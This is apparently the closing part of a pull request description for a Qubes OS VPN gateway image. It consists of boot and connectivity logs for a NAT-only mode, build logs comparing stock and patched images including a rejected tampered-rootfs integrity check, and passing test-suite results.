$ qvm-start vpn-gw   (kernelopts: console=hvc0 rdinit=/sbin/init qip=10.137.0.61 qgw=10.137.0.60 qmode=nat)
gateway boot log (qinit/qvpn lines):
  [2026-12-12 20:39:45] qinit: modules.img mounted (6.18.66-2.qubes.fc41.x86_64)
  [2026-12-12 20:39:46] qinit: NAT-only mode (no VPN): anti-spoofing + inter-qube isolation loaded
  [2026-12-12 20:39:46] qinit: downstream vifs will use address 10.137.0.61
  [2026-12-12 20:39:46] qinit: uplink eth0 10.137.0.61 via 10.137.0.60
  [2026-12-12 20:39:46] qinit: ready - type 'qvpn' for status
$ [gateway console] qvpn status; nft list tables
config : none   available: srv1 srv2 
tunnel : wg0 not created
vifs   : vif364.0=10.137.0.62 vif365.0=10.137.0.63 
killsw : NAT-ONLY (NO VPN)
table inet qnat
[exit 0]
$ [client2] nft insert rule ip qubes input icmp type echo-request accept   (target qube answers pings)
accepted
$ [client2] ping 10.99.9.9   (second qube has network)
1 packets transmitted, 1 received, 0% packet loss, time 0ms
$ [client] ping 10.137.0.63
ping 10.137.0.63 (other downstream qube) -> 3 packets transmitted, 0 received, 100% packet loss, time 2083ms
$ [client] curl http://10.99.9.9:8080/   (NAT out of eth0, expected to work in this mode)
hello-through-the-tunnel
##### VARIANT pr2 DONE
```

</details>

<details><summary>Build of both images and make test</summary>

```text
== host: build-host 7.0.0-1021-aws boot_id <scrubbed>
Sat Dec 12 20:19:40 UTC 2026
== build OS: Ubuntu 24.04.5 LTS
== rootfs64.gz (https://distro.ibiblio.org/tinycorelinux/17.x/x86_64/release/distribution_files/rootfs64.gz)
4eff7d1c521a77f00da07c56dd80d2c9ca4d667bf0919bcb7f05f86bf663a6ae  rootfs64.gz
Preparing worktree (detached HEAD bbcbd6f)

================ build stock at bbcbd6f54684937f37e69fe42f6bdd3d52eb4158 ================
cc -O2 -Wall -Wextra -static -o qvif qvif.c
cc -O2 -Wall -Wextra -static -o qlink qlink.c
qvif:  ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, for GNU/Linux 3.2.0, not stripped
qlink: ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, for GNU/Linux 3.2.0, not stripped
nftables v1.0.9 (Old Doc Yak #3)
fetch-nft: ok (4.7M) -> ./nftb
fetch-wg: wg is not installed here; downloading wireguard-tools (not installing it)...
Get:1 http://us-east-1.ec2.archive.ubuntu.com/ubuntu noble/main amd64 wireguard-tools amd64 1.0.20210914-1ubuntu4 [89.1 kB]
Fetched 89.1 kB in 0s (1005 kB/s)
wireguard-tools v1.0.20210914 - https://git.zx2c4.com/wireguard-tools/
fetch-wg: ok (2.4M) -> ./wgb
build: kernel modules for 6.18.66-2.qubes.fc41.x86_64
-rw-rw-r-- 1 ubuntu ubuntu 3720511 Dec 12 20:19 ~/build/rootfs64.gz
-rw-rw-r-- 1 ubuntu ubuntu 7662565 Dec 12 20:19 initramfs.gz
-rw-rw-r-- 1 ubuntu ubuntu 3941542 Dec 12 20:19 ov2.gz
build: done -> initramfs.gz (kernel 6.18.66-2.qubes.fc41.x86_64)
Preparing worktree (detached HEAD a4e4b88)

================ build pr2 at a4e4b8844a99f2004e78c970c51b2ab4bdad188d ================
cc -O2 -Wall -Wextra -Werror -static -o qvif qvif.c
cc -O2 -Wall -Wextra -Werror -static -o qlink qlink.c
qvif:  ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, for GNU/Linux 3.2.0, not stripped
qlink: ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, for GNU/Linux 3.2.0, not stripped
nftables v1.0.9 (Old Doc Yak #3)
fetch-nft: ok (4.7M) -> ./nftb
fetch-wg: wg is not installed here; downloading wireguard-tools (not installing it)...
Get:1 http://us-east-1.ec2.archive.ubuntu.com/ubuntu noble/main amd64 wireguard-tools amd64 1.0.20210914-1ubuntu4 [89.1 kB]
Fetched 89.1 kB in 0s (7037 kB/s)
wireguard-tools v1.0.20210914 - https://git.zx2c4.com/wireguard-tools/
fetch-wg: ok (2.4M) -> ./wgb
build: verified ~/build/rootfs64.gz (sha256 4eff7d1c521a77f00da07c56dd80d2c9ca4d667bf0919bcb7f05f86bf663a6ae)
build: kernel modules for 6.18.66-2.qubes.fc41.x86_64
-rw-rw-r-- 1 ubuntu ubuntu 3720511 Dec 12 20:19 ~/build/rootfs64.gz
-rw-rw-r-- 1 ubuntu ubuntu 7666642 Dec 12 20:19 initramfs.gz
-rw-rw-r-- 1 ubuntu ubuntu 3945619 Dec 12 20:19 ov2.gz
build: done -> initramfs.gz (kernel 6.18.66-2.qubes.fc41.x86_64)

== nft / wg bundled:
nftables v1.0.9 (Old Doc Yak #3)
wireguard-tools v1.0.20210914 - https://git.zx2c4.com/wireguard-tools/
same nft/wg binaries in both images

== image SHA-256
513395a9641e1feb18420c769a14cbbbd1cc7aef852d0f742ede1c84f612862a  initramfs-stock.gz
9fa43f04235e7c2d442eb48164f6bcd17439a16a6fc2fa131c3974e4edceda05  initramfs-pr2.gz
-rw-rw-r-- 1 ubuntu ubuntu 7666642 Dec 12 20:19 initramfs-pr2.gz
-rw-rw-r-- 1 ubuntu ubuntu 7662565 Dec 12 20:19 initramfs-stock.gz
== PR build.sh check against a tampered rootfs (expect refusal):
build: SHA-256 mismatch for /tmp/l4wg2-tampered.gz
  expected: 4eff7d1c521a77f00da07c56dd80d2c9ca4d667bf0919bcb7f05f86bf663a6ae
  actual  : 2599940753e9ffa557735957832369a59732e7272f123e2df0b54ac105ae8d48
  (set ROOTFS_SHA256=<sha256> only after verifying a newer Tiny Core rootfs64.gz release)
rc=1
build: kernel modules for 6.18.66-2.qubes.fc41.x86_64

gzip: /tmp/l4wg2-tampered.gz: unexpected end of file
-rw-rw-r-- 1 ubuntu ubuntu 7662668 Dec 12 20:19 /tmp/l4wg2-t.gz
-rw-rw-r-- 1 ubuntu ubuntu 3720512 Dec 12 20:19 /tmp/l4wg2-tampered.gz
-rw-rw-r-- 1 ubuntu ubuntu 3941644 Dec 12 20:19 ov2.gz
build: done -> /tmp/l4wg2-t.gz (kernel 6.18.66-2.qubes.fc41.x86_64)
rc=0
BUILD_DONE

== make test stock (bbcbd6f)
ok   bad qwg= falls back to volume default
ok   qwg=<part of name> resolves
== kill switch without /dev/stdin
qvpn: kill switch loaded (nothing forwarded until a tunnel is up)
ok   kill switch loads without /dev/stdin
== qcwg-new.sh (dom0 script, fake qvm-* tools)
48 passed, 0 failed
ALL TESTS PASSED
== make test pr2 (a4e4b88)
ok   bad qwg= falls back to volume default
ok   qwg=<part of name> resolves
== kill switch without /dev/stdin
qvpn: kill switch loaded (nothing forwarded until a tunnel is up)
ok   kill switch loads without /dev/stdin
== qcwg-new.sh (dom0 script, fake qvm-* tools)
48 passed, 0 failed
ALL TESTS PASSED
```

</details>

Fixes #1

Written with AI assistance.
